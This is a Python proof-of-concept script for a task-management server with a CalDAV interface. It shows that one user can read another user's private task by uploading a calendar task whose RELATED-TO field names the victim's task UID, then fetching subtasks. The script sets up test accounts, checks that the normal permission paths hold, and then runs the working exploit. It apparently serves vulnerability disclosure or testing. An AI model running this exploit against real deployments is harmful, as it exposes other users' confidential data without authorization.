import sys, json, base64, uuid, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/")
API = BASE + "/api/v1"

def req(method, url, data=None, headers=None, raw=None):
    h = dict(headers or {})
    body = None
    if raw is not None:
        body = raw.encode()
    elif data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(url, data=body, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def bearer(t): return {"Authorization": "Bearer " + t}
def basic(u, p): return {"Authorization": "Basic " + base64.b64encode(f"{u}:{p}".encode()).decode()}

def make_user(prefix):
    name = prefix + uuid.uuid4().hex[:8]
    pw = "Passw0rd!" + uuid.uuid4().hex[:6]
    st, b = req("POST", API + "/register", {"username": name, "password": pw, "email": name + "@example.com"})
    if st not in (200, 201): fail(f"register {name}: {st} {b}")
    st, b = req("POST", API + "/login", {"username": name, "password": pw})
    if st != 200: fail(f"login {name}: {st} {b}")
    tok = json.loads(b)["token"]
    st, b = req("PUT", API + "/user/settings/token/caldav", headers=bearer(tok))
    if st not in (200, 201): fail(f"caldav token {name}: {st} {b}")
    return name, tok, json.loads(b)["token"]

def vtodo(uid, summary, desc="", extra=""):
    return ("BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//proof//EN\r\nBEGIN:VTODO\r\n"
            f"UID:{uid}\r\nDTSTAMP:20260101T000000Z\r\nSUMMARY:{summary}\r\n"
            + (f"DESCRIPTION:{desc}\r\n" if desc else "") + extra +
            "END:VTODO\r\nEND:VCALENDAR\r\n")

alice, a_tok, a_dav = make_user("alice")
bob, b_tok, b_dav = make_user("bob")

# Alice: private project + task (created through CalDAV like a normal client, UID chosen by the client)
st, b = req("PUT", API + "/projects", {"title": "Alice private"}, bearer(a_tok))
if st not in (200, 201): fail(f"alice project {st} {b}")
a_pid = json.loads(b)["id"]
secret_uid = "victim-" + uuid.uuid4().hex
secret = "SECRET-" + uuid.uuid4().hex[:10]
st, b = req("PUT", f"{BASE}/dav/projects/{a_pid}/{secret_uid}.ics",
            headers=dict(basic(alice, a_dav), **{"Content-Type": "text/calendar"}),
            raw=vtodo(secret_uid, secret + " CEO salary", secret + " confidential description"))
if st not in (200, 201, 204): fail(f"alice caldav put {st} {b}")
st, b = req("GET", f"{API}/projects/{a_pid}/tasks", headers=bearer(a_tok))
a_tasks = [t for t in json.loads(b) if secret in t["title"]]
if not a_tasks: fail("alice task not found")
a_tid = a_tasks[0]["id"]
print(f"[setup] alice task id={a_tid} uid={secret_uid} in project {a_pid}")

# Bob: own project
st, b = req("PUT", API + "/projects", {"title": "Bob project"}, bearer(b_tok))
b_pid = json.loads(b)["id"]

# ---- Controls: the permission rules hold on the normal paths ----
st, b = req("GET", f"{API}/tasks/{a_tid}", headers=bearer(b_tok))
print(f"[control] bob REST GET alice task -> {st}")
if st == 200 or secret in b: fail("control: REST read allowed")
st, b = req("GET", f"{BASE}/dav/projects/{a_pid}/{secret_uid}.ics", headers=basic(bob, b_dav))
print(f"[control] bob CalDAV GET alice task (alice project) -> {st}")
if secret in b: fail("control: caldav GET leaked")
st, b = req("GET", f"{BASE}/dav/projects/{b_pid}/{secret_uid}.ics", headers=basic(bob, b_dav))
print(f"[control] bob CalDAV GET alice task (bob project) -> {st}")
if secret in b: fail("control: caldav GET leaked")
rep = ('<?xml version="1.0" encoding="utf-8"?><C:calendar-multiget xmlns:D="DAV:" xmlns:C="urn:ietf:params:xml:ns:caldav">'
       f'<D:prop><D:getetag/><C:calendar-data/></D:prop><D:href>/dav/projects/{a_pid}/{secret_uid}.ics</D:href></C:calendar-multiget>')
st, b = req("REPORT", f"{BASE}/dav/projects/{b_pid}", headers=dict(basic(bob, b_dav), **{"Content-Type": "application/xml", "Depth": "1"}), raw=rep)
print(f"[control] bob CalDAV multiget REPORT -> {st}, leaked={secret in b}")
if secret in b: fail("control: multiget leaked")
# Bob makes his own task, then tries to relate it to alice's task via REST: denied
st, b = req("PUT", f"{API}/projects/{b_pid}/tasks", {"title": "bob control task"}, bearer(b_tok))
b_ctl = json.loads(b)["id"]
st, b = req("PUT", f"{API}/tasks/{b_ctl}/relations", {"other_task_id": a_tid, "relation_kind": "subtask"}, bearer(b_tok))
print(f"[control] bob REST create relation to alice task -> {st}")
if st in (200, 201): fail("control: REST relation allowed")
st, b = req("GET", f"{API}/projects/{b_pid}/tasks?expand=subtasks", headers=bearer(b_tok))
if secret in b: fail("control: expand leaked before attack")

# ---- Gap: CalDAV PUT with RELATED-TO;RELTYPE=CHILD:<alice uid> ----
bob_uid = "bob-" + uuid.uuid4().hex
st, b = req("PUT", f"{BASE}/dav/projects/{b_pid}/{bob_uid}.ics",
            headers=dict(basic(bob, b_dav), **{"Content-Type": "text/calendar"}),
            raw=vtodo(bob_uid, "bob parent", extra=f"RELATED-TO;RELTYPE=CHILD:{secret_uid}\r\n"))
print(f"[attack] bob CalDAV PUT task with RELATED-TO CHILD alice uid -> {st}")
if st not in (200, 201, 204): fail(f"bob caldav put {st} {b}")

st, b = req("GET", f"{API}/projects/{b_pid}/tasks?expand=subtasks", headers=bearer(b_tok))
print(f"[attack] bob GET own project tasks ?expand=subtasks -> {st}")
leaked = []
try:
    for t in json.loads(b):
        if secret in (t.get("title") or "") or secret in (t.get("description") or ""):
            leaked.append(t)
except Exception:
    pass
if not leaked:
    fail("gap not shown: alice's task not returned")
t = leaked[0]
print(f"[attack] leaked task id={t['id']} project_id={t['project_id']} title={t['title']!r} description={t.get('description')!r}")
if t["project_id"] != a_pid: fail("unexpected project")
print("PROOF: OK")
sys.exit(0)
